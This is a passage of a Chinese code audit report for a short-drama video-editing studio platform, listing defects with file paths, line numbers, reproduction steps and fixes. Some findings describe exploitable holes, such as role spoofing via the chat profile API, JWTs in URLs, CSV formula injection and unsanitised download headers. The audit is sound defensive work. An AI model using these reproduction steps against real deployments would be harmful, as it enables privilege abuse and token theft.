  - `services/core-engine/internal/editing/roughcut_workflow_mix.go:341`（`TransferRoughCutSession` 传入 `probed=nil`，丢弃前一步粗剪刚探测出的真实视频元数据与路径）
- **问题根因**：工作流编排框架与断点续作 JSON 已搭好，但核心步骤执行函数仍是占位桩代码。
- **复现路径**：在「剧集制作工作流」或「剧集分集工作流」放入 3 个真实 MP4 视频运行 -> 提示“全部完成” -> 检查输出目录，无任何裁剪成片，仅有一组纯色图片与空素材草稿。
- **可落地修复方案**：
  1. 在 `RunProductionWorkflow` 中真实遍历 `req.InputDir` 匹配分集视频，调用 FFmpeg 执行 2K 横/竖屏智能裁切与首帧封面合帧（优先复用 `absExistingCovers`），并将真实输出视频路径传入 `BuildJianyingDraft`。
  2. 在 `TransferRoughCutSession` 中持久化并回传粗剪阶段探测到的 `probed` 媒体清单，确保转入「花花剪辑」时间线后每段素材均可真实预览与导出。

#### [P1-14] 剪映 6.0.1 工具链窄结构体破坏真实工程特效、重置字幕样式、静音导出及共享库个人隔离
- **精确路径与行号**：
  - `services/core-engine/internal/editing/jianying_tools.go:171,257-267,498`（`ApplyJianyingBatch` 与 `SplitJianyingDraft` 将剪映 `draft_content.json` 解码为精简 Go 结构体再写回，原草稿中所有滤镜、转场、关键帧、特效、贴纸、蒙版、音频变速字段全部被静默丢弃；且批量处理将文字样式覆盖为默认纯白）
  - `services/core-engine/internal/timeline/jianying.go:122-133,319`（`BuildJianyingDraft` 写死视频片段 `vol := 0.0`，导出到剪映后主视频轨全部静音）
  - `services/core-engine/internal/editing/jianying_tools.go:585-666`（`jianying-draft-library` 把归档文件存在 `userID` 私有子目录，团队成员之间互相不可见）
- **问题根因**：未采用 JSON AST 未知字段保留（`map[string]json.RawMessage`）方式做增量修补；导出音量逻辑误以为总有分离独立音轨；共享库误用了个人沙箱路径。
- **复现路径**：用剪映 6.0.1.11779 做一段带特效、贴纸和花字的草稿 -> 用「剪映草稿分集」或「剪映一键处理」处理 -> 在剪映打开结果，特效/贴纸/花字样式全部消失；用「花花剪辑」导出的草稿在剪映里无原声。
- **可落地修复方案**：
  1. 剪映草稿读写全面重构为 **保留未知字段的通用 JSON Patch 模式**（仅精确修改 `tracks`/`segments` 时间区间或目标属性，其余 `materials`、`keyframes`、`effects`、`extra_info` 100% 原样保留）。
  2. `BuildJianyingDraft` 仅在显式存在解绑分离音轨时将原视频轨静音，普通音画一体视频片段保持 `vol = 1.0`。
  3. 云端模式下 `jianying-draft-library` 改用团队共享根存储并记录上传者/项目标签与角色权限，真正实现“A 上传、B 还原”。

#### [P1-15] 时间线撤销遗漏字段与回滚缺口、首帧替换覆盖多帧重编码、黑边检测吞错报“通过”
- **精确路径与行号**：
  - `services/core-engine/internal/timeline/timeline.go:1248,1424-1480`（`captureSnapshot`/`restoreSnapshot` 未包含 `SeparateBilingualTracks` 与 `GlobalSpeed`，撤销/重做后状态漂移；`ResolveAdjacentDuplicate` 校验不变量报错后遗漏调用 `rollbackMutation()` 留下脏状态）
  - `services/core-engine/internal/editing/video_utilities.go:174`（首帧替换使用 `enable='lt(t,0.04)'` 叠加封面图，30fps 会盖掉前 2 帧、60fps 盖掉前 3 帧，且强制全片重编码速度慢、画质受损）
  - `services/core-engine/internal/editing/video_utilities.go:450`（黑边检测器调用 FFmpeg 失败或超时时直接忽略错误，输出 `status: "通过"`）
- **问题根因**：快照结构体漏同步新增字段；FFmpeg 滤镜按固定 40ms 估算单帧而非 `eq(n,0)`；异常路径未把失败状态透传给报告。
- **复现路径**：在花花剪辑把全局倍速调为 1.25x 后再做一次剪切并点撤销，倍速与双语分轨设置未随快照一致还原；拔掉/损坏视频触发黑边检测超时，界面仍显示绿标“通过”。
- **可落地修复方案**：补全快照字段并在 `ResolveAdjacentDuplicate` 失败路径调用 `rollbackMutation()`；首帧替换改为精确帧条件 `enable='eq(n,0)'` 并优先采用仅重编码首个 GOP 再 `-c copy` 拼接其余段的高速无损方案；黑边检测遇到 FFmpeg 非 0 退出码或超时明确标记 `status: "检测失败"` 并展示真实 stderr 摘要。

#### [P1-16] 831 定时续点无后台调度器永不自动触发，831 资产图上传缺少项目选择器
- **精确路径与行号**：
  - `services/core-engine/internal/assistant831/service.go:755-820`（保存了 `ScheduledAt` 和 `ContinuousRetry`，但全服务无任何 ticker / 后台调度 goroutine 去唤醒定时批次或持续续点失败镜头，必须人工反复点按钮）
  - `apps/workspace-web/m8.js:2871-2907`（`831-asset-upload` 页面缺少剧本作品下拉选择器，永远回退 `proj_default`，无法为新建或选中的 831 剧集上传资产图）
- **问题根因**：只实现了状态字段持久化，未实现后台任务执行循环；前端未拉取 `/api/v1/831/meta` 绑定 `projectId` 选择器。
- **复现路径**：在「剧集下载 & 定时续点」设定 2 分钟后定时启动 -> 超过 2 分钟批次永久停留在 `scheduled` 永不执行；新建剧本《测试剧 B》后进入「批量上传资产图」无法切换到《测试剧 B》。
- **可落地修复方案**：在 `assistant831.Service` 启动受 `context.Context` 管理的后台调度器（每 15 秒扫描到期 `scheduled` 批次与退避到期 `continuous_retry` 镜头，遵守并发上限与 429 指数退避）；`m8.js` 顶部补充剧本作品下拉选择器并联动 `m5State.a831SelectedProjectId`。

#### [P1-17] 音效库从不播放真实本地挂载音频文件（全部播放 1.8 秒合成蜂鸣音）
- **精确路径与行号**：
  - `services/core-engine/internal/creation/audio_video_docx.go:978-984,1085-1095`（`loadExternalAudioIndex` 仅解析分类与标题，**根本不解析本地音频文件路径**；`ServeLibraryAudioStream` 无论内置还是本机索引条目，全部调用 `synthesizeAudioPreviewWAV` 实时合成 1.8 秒单调电子波形）
- **问题根因**：本地音效索引解析器与音频流服务停留在原型占位实现。
- **复现路径**：在「音乐音效库」或「BGM 智能推荐」点击任意一首“打斗音效/古风悬疑配乐”试听 -> 听到的全是 1.8 秒人工电子蜂鸣音，完全不是真实音乐或音效。
- **可落地修复方案**：解析外部索引中的真实相对/绝对文件路径并纳入沙箱白名单校验；`ServeLibraryAudioStream` 优先用 `http.ServeFile`（支持 Range 拖拽进度条）直出真实音频文件（`.mp3/.wav/.flac/.ogg/.m4a`），并内置一批真实免版权短音效采样文件替代纯正弦合成。

#### [P1-18] 去字幕工具预览 `object-fit: cover` 致框选坐标严重偏移，后端 60s 超时过短且音频直拷易失败
- **精确路径与行号**：
  - `apps/workspace-web/app.js:11284`（`<video ... style="width:100%;height:100%;object-fit:cover;">` 会把 16:9 横屏视频左右裁掉一大截或把 9:16 竖屏上下裁掉，导致框选百分比与真实视频像素错位）
  - `services/core-engine/internal/creation/audio_video_docx.go:894,902`（硬编码 `60 * time.Second` 超时不足以处理 2 分钟以上高清剧集；输出 `.mp4` 写死 `-c:a copy`，遇到源视频是 `.avi`/`.mkv` 内含 PCM/Vorbis/Opus 音频时会直接封装失败）
- **问题根因**：预览容器未按视频真实 `videoWidth/videoHeight` 等比呈现；FFmpeg 转码参数未适配多样化封装与长片耗时。
- **复现路径**：对一个 16:9 横屏短剧视频在 360px 宽竖框内框选底部字幕执行擦除 -> 导出视频擦除的位置严重偏离字幕区；导入含 PCM 音频的 `.mov`/`.avi` 直接报错退出。
- **可落地修复方案**：
  1. 预览区改为 `object-fit: contain` 并根据 `<video>` 的 `loadedmetadata` 动态让 `#subCropStage` 精确匹配视频真实宽高比，确保框选坐标 1:1 映射到真实像素。
  2. 后端改为异步任务（或按片长动态计算超时，保底 10 分钟），音频流根据源编解码器判断：AAC 直接 `-c:a copy`，其他编码自动 `-c:a aac -b:a 192k`。

#### [P1-19] 云端审片工作台跨成员播放 404 黑屏，且任意成员可自行审批通过
- **精确路径与行号**：
  - `services/core-engine/internal/studio/service.go:822-868`（`ReviewSession` 全局列表共享，但仅存相对路径 `VideoPath`）
  - `services/core-engine/cmd/core-engine/m5_routes.go:167-215` + `apps/workspace-web/app.js:9961`（前端拼 `/api/v1/sandbox/media?path=<videoPath>`，但 `/api/v1/sandbox/media` 只在**当前登录者自己的私有沙箱**里找文件）
- **问题根因**：审片记录是团队全局共享的，而视频存储位置却是按个人隔离的；同时 `UpdateReviewAnnotationStatus` 未区分“提交人（仅可标为已返修）”与“审片人/组长（才可标为核验通过）”。
- **复现路径**：云端模式成员 A 上传视频 `media/ep01.mp4` 并发起审片 -> 成员 B（导演/审片）登录打开「审片工作台」选中该场次 -> 视频播放器请求成员 B 沙箱内的 `media/ep01.mp4` 返回 `404` 黑屏无法审片！
- **可落地修复方案**：发起审片时将视频归档（或硬链接）至团队共享审片介质目录 `/api/v1/studio/reviews/media/{sessionId}`（校验团队会话成员权限），不再直接引用上传者私有沙箱路径；增加角色流转控制，禁止创建者自己把自己的问题点标为 `approved`。

#### [P1-20] 费用核算台账三大缺陷：编辑覆写 `projectId`、扫描漏拉全团队 831 批次、缺权限与删除接口
- **精确路径与行号**：
  - `services/core-engine/internal/studio/m8_features.go:418`（编辑已有条目若请求未传 `projectId`，`defaultStr(req.ProjectID, "PRJ_"+randHex)` 会把原项目 ID 覆写为随机乱码）
  - `services/core-engine/cmd/core-engine/m8_routes.go:280`（全剧集费用扫描调用 `a831Svc.ListGenerationBatches(actor.UserID)`，只扫描操作人自己的批次，漏掉全工作室其他 7 个组的 831 生视频消耗）
  - `services/core-engine/cmd/core-engine/m8_routes.go:240-264`（任意普通员工都能修改全工作室任意组的费用账本，且没有删除误录条目接口）
- **问题根因**：更新与新增共用覆写逻辑未保留旧值；跨模块数据聚合误用个人筛选参数；缺少财务台账 RBAC。
- **复现路径**：管理员点「全量扫描核算」发现组员 B 生成的 831 视频全部未入账；编辑任意一条记录金额后发现其 `projectId` 变成随机 `PRJ_XXXXXX`。
- **可落地修复方案**：编辑已有记录时仅在 `req.ProjectID != ""` 才更新；管理员执行全量扫描时调用 `a831Svc.ListAllGenerationBatches()` 聚合全团队数据；增加费用台账管理员/财务角色写删校验与删除端点。

#### [P1-21] 文件上传/下载管道多重缺陷：临时文件泄漏、大文件整读进 RAM 致 OOM、URL 编码与白名单不一致
- **精确路径与行号**：
  1. **漏清理 Multipart 临时文件（5 处）**：`cmd/core-engine/editing_routes.go:57`、`m5_routes.go:368,957`、`m8_routes.go:382,486` 均调用了 `r.ParseMultipartForm(...)` 但未加 `defer r.MultipartForm.RemoveAll()`，大文件上传落盘到系统 `TEMP` 目录永不释放，长期运行撑爆 C 盘。
  2. **整文件读入内存 OOM（3 处）**：`editing_routes.go:67`（260MB 整读）、`studio/m8_features.go:1276`（128MB 整读）、`editing/video_utilities.go:773`（`os.ReadFile` 将整部视频完整读进 RAM 算哈希，几百 MB~几 GB 成片直接内存溢出）。
  3. **URL 未编码与扩展名白名单不一致**：`m5_routes.go:155`、`studio/m8_features.go:1202,1302`、`creation/audio_video_docx.go:921` 直接拼原始路径到 `?path=` 未经 `url.QueryEscape`（含 `#`/`%`/`&`/空格的文件全部 404）；`m5_routes.go:135-144` 允许列出的 `.mkv/.m4a/.ogg/.aac/.bmp` 被同文件第 `186-206` 行 `/sandbox/media` 拒绝返回 400。
  4. **`Content-Disposition` 头未消毒**：`m5_routes.go:665,748`、`studio/m8_features.go:1330` 直接拼接文件名进 `filename="%s"`，含引号或控制字符可破坏响应头。
- **复现路径**：上传名为 `第1集#终版 100%.mp4` 的文件到 NAS 或沙箱后点击下载/播放 -> 404 失败；对 2GB 视频执行顺序重命名哈希扫描触发剧烈内存飙升。
- **可落地修复方案**：所有 `ParseMultipartForm` 统一加 `defer r.MultipartForm.RemoveAll()`；所有上传与文件哈希全面改用流式 `io.Copy` + `io.LimitReader`（零整文件 RAM 缓冲）；统一封装 `safeDownloadURL`（使用 `url.QueryEscape`）与 RFC 5987 `safeContentDisposition` 辅助函数；统一 `/sandbox/files` 与 `/sandbox/media` 的媒体扩展名白名单。

#### [P1-22] 即时聊天 2.0 状态与安全缺陷：全员 `@所有人` 开关重启失效、自设组长身份、撤回附件未禁下、WAL 不压缩
- **精确路径与行号**：
  - `services/core-engine/internal/chat/service.go:171`（`allowMemberMentionAll` 仅存内存字段未持久化，服务重启即恢复默认）
  - `services/core-engine/internal/chat/service.go:1627-1638`（更新个人资料接口允许普通用户自由填写 `teamRole: "Leader"` 伪装组长/管理员标识）
  - `services/core-engine/internal/chat/service.go:1798-1812`（`AvatarURL` 直接引用聊天附件 URL 但未做公开/跨频道鉴权区分）
  - `services/core-engine/internal/chat/media.go` & `service.go:1999`（消息撤回后只改消息标记，原图片/视频/语音附件 URL 仍可无限下载；WAL 日志仅追加永不运行期 Compaction，长期运行文件无限膨胀）
- **复现路径**：普通员工调用 `POST /api/v1/chat/profile` 设置 `teamRole: "Leader"` 即可冒充组长；撤回误发的机密分镜图后，原图 URL 依然 `200 OK` 可下载。
- **可落地修复方案**：将 `allowMemberMentionAll` 写入持久化元数据；限制 `teamRole` 仅管理员可通过后台修改；撤回消息时同步标记对应媒体附件为 `recalled` 并拒绝下载（或物理删文件）；增加后台定时 WAL 压缩归档任务。

#### [P1-23] 工作室工具与海外榜单多处业务逻辑与契约小缺陷
- **精确路径与行号**：
  1. **薪资计时卡午休重叠双扣 & 拒绝跨夜班**：`services/core-engine/internal/studio/service.go:125-130,524-530`（当手动暂停区间与午休重叠时扣除两次导致工时倒扣；设置 20:00~04:00 晚班被 `workEnd <= workStart` 直接报错拒绝）。
  2. **剧集数据日报 CSV 公式注入**：`services/core-engine/internal/studio/memo_metrics.go:791-800`（未对 `=`, `+`, `-`, `@` 开头的单元格加单引号转义，Excel 打开导出 CSV 可触发 DDE/公式执行）。
  3. **海外剧榜单校验阈值前后端冲突**：`apps/workspace-web/m10_overseas.js:2318-2319` 允许录入集数高达 `2000`、平均单集时长低至 `5s`，但 `services/core-engine/internal/overseasrank/service.go:1469-1474` 强制拦截 `episodes > 500` 或 `avgEpisodeSec < 10`。
  4. **打戏提示词推送画布并发覆盖**：`services/core-engine/cmd/core-engine/m5_routes.go:794-839` 先 Export 整个房间再拼接节点后整体 Import，期间其他协作用户对画布的编辑会被瞬间覆盖丢失。
- **复现路径**：在海外榜单录入一部 600 集超长短剧或 8 秒微短剧，前端放行但后端 400 报错；在薪资卡尝试设置夜班 18:00–02:00 保存失败。
- **可落地修复方案**：薪资卡合并重叠区间后再扣减并支持跨日班次（`end < start` 视作次日）；导出 CSV 统一加公式前缀转义；统一海外榜单前后端区间约束（如集数 `1~2000`、时长 `5~3600s`）；`push-canvas` 改为调用 `collab.Hub.AppendNodesAtomic` 增量原子追加节点。

#### [P1-24] 前端认证与请求链路缺陷：8 处裸 `fetch` 绕过统一拦截、JWT 明文拼入 URL、`POST` 引发授权轮询风暴
- **精确路径与行号**：
  - 裸 `fetch` 遗漏 `X-Huahua-Machine-Id` 与 401/402 处理：`apps/workspace-web/app.js:5297,6278,6637,9469,11240` 与 `apps/workspace-web/m8.js:1168,2598,2796`
  - JWT 拼入 URL 查询参数 `?token=`：`apps/workspace-web/app.js:141,4260,8913`（所有媒体 `<img>/<video>/<audio>/<a>` 和 WS 链接都将 7 天长效 JWT 暴露于 URL、代理日志、浏览器历史与 Referer）
  - 高频 `POST` 冗余轮询：`apps/workspace-web/app.js:195-202`（几乎每次 `POST` 都额外无节流发出一个 `GET /api/v1/license/status`）
- **复现路径**：登录云端后打开 DevTools Network 面板，可见所有图片/音频请求 URL 均含完整 `Bearer JWT`，且在时间线连续点 10 次操作发出 20 次请求；Token 过期后上传文件静默报错而不弹登录窗。
- **可落地修复方案**：
  1. 封装统一 `apiUpload(path, formData)` 与 `apiDownloadBlob(path, filename)` 复用 `api()` 的 Header 注入与 401/402/403 全局拦截。
  2. 引入**短效单资源媒体票据**（有效期 60 秒、绑定资源路径与用户，如 `POST /api/v1/auth/media-ticket`）或使用同源 `HttpOnly; SameSite=Lax` Cookie 鉴权静态媒体流，彻底消除 URL 中的长效 JWT。
  3. 对 `refreshLicenseStatus` 增加 5 秒节流或仅在服务端响应头返回 `X-Huahua-License-Dirty: 1` 时刷新。

---

### 🟡 P2：业务流程合理性、降级体验与单机/云端一致性改进（14 项）

#### [P2-01] 云端生产模式自动灌入虚拟演示数据，污染真实工作室账本
- **精确路径与行号**：`services/core-engine/internal/studio/m8_features.go:1379-1465`、`internal/studio/service.go`（`seedDefaultsIfEmpty`）、`internal/assistant831/service.go`（`seedDemoProjects`）、`internal/ecosystem/service.go`（`seedDefaults`）
- **问题根因**：首次空库启动时无论 `--mode local` 还是 `--mode server` 都自动插入“风雪断魂刀”“1组~3组虚假费用”“演示剧集”等假数据，工作室老板刚部署云端服务器就看到几千块假成本与假剧本，还得一条条手工清理（且部分模块还没删除按钮）。
- **复现路径**：用全新数据目录启动 `core-engine --mode server` -> 打开费用核算、剧集台账、831 批量分析、剧集数据日报，全部充斥虚假数据。
- **可落地修复方案**：`--mode server` 默认零演示数据启动（呈现干净引导空态页）；仅当管理员显式点击「导入演示样例」或传参 `--seed-demo` 时才写入样例，且支持一键清空演示数据。

#### [P2-02] 缺少外部依赖（FFmpeg / Photoshop / 本地 VoxCPM / 831 Cookie / 洛雪音乐）时降级不透明
- **精确路径与行号**：`internal/editing/roughcut_workflow_mix.go`、`internal/editing/video_utilities.go`、`internal/creation/audio_video_docx.go`、`apps/workspace-web/app.js:6571,11034,11270`
- **问题根因**：当前多处模块在未安装 FFmpeg / VoxCPM / Photoshop 时仍允许点击执行并给出绿色“✅ 完成”提示（实际产出占位图、蜂鸣音或空草稿），剪辑师导出后交给导演才发现翻车，浪费大量工时。
- **复现路径**：在未装 FFmpeg 的新电脑执行剧集制作工作流、粗剪或去字幕，界面没有事前明确阻断或高亮“需先装 FFmpeg”，部分功能甚至返回成功提示。
- **可落地修复方案**：在工作台顶部和每个依赖外部工具的模块入口引入**能力探测徽章（Runtime Capability Guard）**，明确区分「真实引擎就绪（绿）」「模拟预览模式（黄，明确声明产出非成品且 0 扣费）」「缺少依赖不可执行（红，附一键跳转安装/配置引导）」。

#### [P2-03] 单机本机模式与云端多人团队模式切换存在数据割裂，缺乏同步/迁移机制
- **精确路径与行号**：`apps/workspace-web/app.js:473-523`、`internal/editing/jianying_tools.go`、`internal/studio/service.go`
- **问题根因**：剪辑师在家里离线（单机模式）做的备忘录、时间线项目、831 剧本、剪映草稿，到公司切到云端团队服务器后全部“消失”看不见，且没有“将本机项目/草稿一键上传同步到云端”或“从云端拉取到本地离线编辑”的桥接能力。
- **复现路径**：本机模式新建 2 个花花剪辑项目与 3 条备忘录 -> 点击左上角切换到云端服务器 -> 列表完全切换为远端数据，无法直接迁移本机刚做完的草稿。
- **可落地修复方案**：在「连接模式」切换弹窗及花花剪辑/备忘录/草稿库页面新增「☁ 同步至云端」与「⬇ 离线缓存至本机」动作，利用桌面端同时能访问 `location.origin`（本机微内核）与 `remoteUrl`（云端）的双连接优势，实现单点跨端项目包导入/导出。

#### [P2-04] 花花桌宠原生悬浮窗与浏览器降级层仅绘极简几何圆，与 469 项角色目录名实不符
- **精确路径与行号**：`apps/desktop-shell/Program.cs:1528-1695`（`DesktopPetOverlayForm` 硬编码 4 套 GDI+ 圆球绘制）、`apps/workspace-web/app.js:11492-11509`（浏览器层仅区分 `whale-musume` 与默认猫两套 SVG）
- **问题根因**：后端目录提供了 469 项角色元数据，但前后端视觉层并未实际加载对应角色精灵帧/PNG 序列图，用户切换不同角色看到的都是同一个简笔画圆球。
- **复现路径**：在「花花桌宠 & 鲸鱼娘」从列表任选非猫/非鲸鱼角色 -> 桌宠外观无任何变化。
- **可落地修复方案**：建立按需加载的桌宠资源包机制（优先读取本机 `assets/pets/<characterId>/*.png` 精灵帧或按目录名渲染对应缩略图，缺失资源时明确提示“需下载该角色扩展包”而非静默回退同款圆球）。

#### [P2-05] 剪辑与成片 12 项工具路径仍需手工敲打目录字符串，不符合剪辑师高频作业直觉
- **精确路径与行号**：`apps/workspace-web/app.js:7586,7838,7972,8088,8514,8627,8775`
- **问题根因**：粗剪、工作流、混剪、剪映批处理、首帧替换、黑边检测、顺序重命名均要求手输 `media`、`drafts`、`covers` 等文本路径；在桌面壳环境中未提供原生文件夹选择器（`FolderBrowserDialog` 桥接）和沙箱可视化目录树，也未实现“选中一部剧集后 12 工具自动继承同一套素材/草稿目录”。
- **复现路径**：剪辑师每换一个剪辑工具都要反复手输或粘贴路径，输错一个斜杠即报错。
- **可落地修复方案**：在桌面壳通过 `WebView2 postMessage` 暴露受沙箱许可管理的原生“选择文件夹/文件”对话框，同时在前端新增「当前作业剧集上下文栏」，一处选定素材/封面/草稿目录后 12 个剪辑工具自动联动填充。

#### [P2-06] Codex 实时剪辑指令解析实为关键词匹配而非真实 LLM/MCP 智能体
- **精确路径与行号**：`services/core-engine/internal/editing/service.go:780-870`
- **问题根因**：自然语言输入框后端仅靠 `strings.Contains` 匹配几个预设词（如“加速”“双语”“去重”），剪辑师输入真实业务需求如“把第 3~5 镜中超过 4 秒的慢镜头切短到 2.5 秒并加淡入”会无法理解或落入默认动作。
- **复现路径**：输入任意复杂中文剪辑指令执行 -> 返回固定预设动作或提示未命中。
- **可落地修复方案**：将 Codex 自然语言指令接入真实 Function-Calling / Tool-Use LLM（复用 `yingce` 模型通道，输出严格 JSON Schema 的时间线操作数组 `[]TimelineOp`），在服务端先做预演 Diff 展示给剪辑师确认再执行，并支持一键撤销。

#### [P2-07] 831 助手 6 项工具尚未打通 `w2.831xz.com` 真实会话 Cookie 托管与风控退避
- **精确路径与行号**：`services/core-engine/internal/assistant831/service.go`、`asset_upload.go`
- **问题根因**：目前 831 套件仅在本地 JSON 库内自闭环运行，未提供加密托管 831 登录 Cookie、自动探测登录态过期、实时拉取线上项目/分镜/资产槽位与上传真图的真实 HTTP 客户端层。
- **复现路径**：在「剧集下载」「资产上传」「剧本下载」中无法看到工作室在 `w2.831xz.com` 上的真实剧目。
- **可落地修复方案**：新增 AES-GCM 加密的 831 凭据管理器（复用 `payment/crypto.go` 加密机制），提供“测试连通性/刷新登录态”状态灯、真实 `w2.831xz.com` 请求适配器与 429/风控退避策略；无有效 Cookie 时明确提示引导绑定而非输出模拟成功。

#### [P2-08] 审片工作台、剧集协作台账与今日工作任务缺少状态机联动闭环
- **精确路径与行号**：`services/core-engine/internal/studio/service.go`、`apps/workspace-web/app.js:9690-10100`
- **问题根因**：短剧工作室真实流水线是“今日任务派单 -> 剪辑产出 -> 提交审片 -> 批注返修 -> 组长终审通过 -> 自动推进剧集台账进度并触发费用核算”，目前 4 个模块彼此孤立，同一部剧名和集数要在 4 个页面重复手填 4 遍。
- **复现路径**：在「审片工作台」通过第 30 集后，「今日工作任务」和「剧集协作台账」仍停留在“剪辑中”，需手工逐页更新。
- **可落地修复方案**：以 `dramaId + episodeNo` 作为跨模块统一主键，支持从「今日任务」一键发起审片、审片全部批注 `approved` 后自动同步推进「剧集台账」交付状态并回写任务核对时间。

#### [P2-09] 管理员后台高危操作缺少二次确认与操作审计日志（Audit Log）
- **精确路径与行号**：`apps/workspace-web/app.js:2300-2395`、`services/core-engine/cmd/core-engine/main.go`（`/api/v1/admin/*`）
- **问题根因**：撤销全员令牌、解绑授权码、冻结机器、修改支付商户私钥等极高危操作均为单次点击立即生效，且缺少不可篡改的“谁在何时改了哪项配置”审计轨迹。
- **复现路径**：管理员误触「强制踢下线/撤销令牌」或「解绑设备」瞬间生效，事后无审计日志可追溯。
- **可落地修复方案**：前端对所有破坏性管理操作统一加“输入确认词/二次确认弹窗”；后端新增独立追加式 `admin_audit.log`（记录操作人、IP、时间、动作、变更前后摘要）并在后台开放检索视图。

#### [P2-10] 充值中心沙盒测试模式与生产模式边界提示不足，卡密生成入口与用户充值页混放
- **精确路径与行号**：`apps/workspace-web/app.js:1501-1643,1744-1768`
- **问题根因**：充值页同时呈现面向普通用户的卡密兑换框与面向管理员的「生成 888 积分新卡密」按钮（普通用户点下去才弹 403 报错），且沙盒模式开启时缺少醒目的全页警告横幅。
- **复现路径**：普通云端用户进入充值中心，看到“管理员生成卡密”按钮点击后收到红色报错 toast。
- **可落地修复方案**：按 `state.conn.user.role === "admin"` 条件渲染管理操作或将其统一收拢至「管理员后台」；沙盒模式启用时在充值页顶部展示高对比黄色横幅「⚠️ 当前为沙盒测试支付模式，仅供内部联调」。

#### [P2-11] 新电脑使用教程缺少“一键本机环境自检”交互诊断
- **精确路径与行号**：`apps/workspace-web/m8.js`（`renderUsageGuidePage`）、`apps/workspace-web/assets/usage-guide/index.html`
- **问题根因**：新入职剪辑师拿到新电脑后仍需纯人工对照文字逐项检查剪映版本（6.0.1.11779）、FFmpeg、沙箱读写权限、硬件机器码、云端服务器连通性。
- **复现路径**：打开「新电脑使用教程」仅能阅读静态图文，无法点击按钮验证本机到底缺什么。
- **可落地修复方案**：在教程页顶部嵌入“🔍 一键开箱自检面板”，并发探测 `/api/v1/health`、`/api/v1/editing/runtime`、`/api/v1/license/status` 及常见剪映草稿目录存在性，逐项亮绿灯/红灯并给出一键修复跳转。

#### [P2-12] 桌面壳、安装器与前端多处文案/边界瑕疵
- **精确路径与行号**：
  - `apps/desktop-shell/Program.cs:598`、`packaging/installer-src/SetupProgram.cs:767`、`apps/workspace-web/m8.js:480,2855`（多处仍写“43 项工具”，而 `catalog/tools.go` 已为 **44 项工具**）
  - `packaging/installer-src/SetupProgram.cs:241`（当 `DriveInfo` 探测异常返回 `FreeSpaceMB == 0` 时条件跳过磁盘空间检查，可能把软件装到满盘导致静默损坏）
  - `apps/workspace-web/index.html` 与 `apps/workspace-web/m12_boot_cat.js`（新落地的启动猫动效脚本当前尚未在 `index.html` 注册引入，需与后续集成窗口对齐加载顺序）
- **问题根因**：功能从 43 项扩容至 44 项后文案未统一从 `/api/v1/catalog` 动态读取；安装器容错分支过于宽松。
- **复现路径**：启动安装器或查看托盘/首页文案均可见“43 项工具”字样与侧栏实际 44 项不符。
- **可落地修复方案**：前端文案动态读取 `state.tools.length`；桌面壳与安装器更新为 44 项（或动态读取构建清单）；`SetupProgram.cs:241` 将 `FreeSpaceMB <= 0` 改为显式警告并询问用户确认而非直接放行。

#### [P2-13] 长耗时音视频处理采用同步 HTTP 请求阻塞，缺异步任务队列、实时进度与取消能力
- **精确路径与行号**：`cmd/core-engine/editing_routes.go`、`cmd/core-engine/m5_routes.go:880-940`（粗剪、工作流、首帧替换、黑边扫描、去字幕均为同步阻塞 HTTP POST）
- **问题根因**：短剧成片批处理动辄 3~15 分钟，同步 HTTP 在浏览器、反向代理（Nginx 默认 60s）下极易触发 `504 Gateway Timeout`，用户看不到处理到第几集，也无法中途取消，还容易重复点击导致服务端并发跑多个 FFmpeg 挤爆 CPU。
- **复现路径**：对 30 集高清视频发起首帧封面替换或黑边扫描 -> 页面卡在 toast 提示无进度 -> 反代 60 秒断连。
- **可落地修复方案**：抽离统一的 `internal/jobqueue` 异步任务中心（含任务状态、百分比进度、当前处理文件名、日志尾部、`Cancel(jobID)` 与 WS/SSE 推送），所有 FFmpeg/批量处理工具改为提交即返回 `jobId` 并在底栏全局任务抽屉实时展示进度。

#### [P2-14] 即时聊天与备忘录缺乏大图缩略图压缩及本机缓存配额治理
- **精确路径与行号**：`services/core-engine/internal/chat/media.go`、`services/core-engine/internal/studio/memo_metrics.go`
- **问题根因**：剪辑师经常直接 `Ctrl+V` 粘贴 4K 截图或几 MB 原图进聊天与备忘录，服务端原样保存且前端消息列表直接加载原图，聊天历史积累数月后滚动加载占用大量内存与带宽。
- **复现路径**：在聊天群连发 30 张 4K 截屏，滚动列表时网络面板加载上百 MB 原图。
- **可落地修复方案**：上传图片时服务端异步生成一份 480px 宽 WebP/JPEG 缩略图供列表渲染，点击灯箱再加载原图；为本机微内核提供“附件缓存清理与空间统计”设置项。

---

## 3. 跨模块系统性架构建议

### 3.1 前端架构治理：拆分 12,326 行巨石 `app.js` 与局部响应式渲染
1. **现状痛点**：`apps/workspace-web/app.js`（12,326 行）+ `m8.js`（4,061 行）+ `m10_overseas.js`（2,747 行）合计近 **2 万行无模块化的全局作用域脚本**，大量使用 `vp.innerHTML = ...` 全量重写 DOM 和全局 `window.xxx` 回调，直接催生了 P1-05（表单重绘清空）、P1-06（IME 输入法中断）、P1-07（跨文件定时器/页签冲突）等系统性 Bug。
2. **治理方案**：
   - 采用原生 ES Modules（无需强制引入重型构建链即可在 WebView2 现代 Chromium 中直接运行），按五大业务域拆分为 `modules/{core,editing,a831,creation,ecosystem}/` + 公共 `shared/{http,state,disposer,ui}.js`。
   - 严禁“按钮/输入框操作后整页重绘 `vp.innerHTML`”，推行“骨架容器只挂载一次 + 数据区/结果区局部更新”模式，所有搜索输入框统一复用 `debounceInput` 且监听 `compositionstart/end`。
   - 建立集中式 `RouteDisposer`：每次 `navigateTo` 自动注销上一页面的 `setInterval`、`requestAnimationFrame`、页面级 `WebSocket` 与 `MediaStream`。

### 3.2 统一网络请求、错误展示与安全媒体流通道
1. **消灭裸 `fetch` 与空 `catch (_) {}`**：全站现有 8+ 处裸 `fetch` 与 26+ 处空 `catch`，应全部收口至 `shared/http.js`（提供 `apiJSON`、`apiUpload`、`apiDownloadBlob`），统一注入 `Authorization`、`X-Huahua-Machine-Id`、统一处理 `401` 重登、`402/403` 授权弹窗、`413` 文件超限和网络断线重试提示；对非预期异常输出结构化诊断日志供「Bug 反馈」一键附带。
2. **告别 URL 明文 JWT（`?token=`）**：所有 `<img src>`、`<video src>`、`<audio src>`、`<a>` 下载与 WebSocket 连接改为申请 60 秒短效资源票据（或同源 `HttpOnly` Cookie），彻底堵死代理日志与历史记录泄露 7 天长效 JWT 的风险。

### 3.3 安全、计费与防破解统一中间件基线
1. **单点鉴权与防越权中间件**：将 `requireAuth`、`requireAdmin`、`requireLocalNonce`、`rateLimit` 下沉为标准 HTTP 中间件链，避免每个路由手工写 `if mode == "server"` 导致像 `reset-demo`、`m7_routes` 握手、`/api/v1/yingce/media/` 那样频发遗漏。
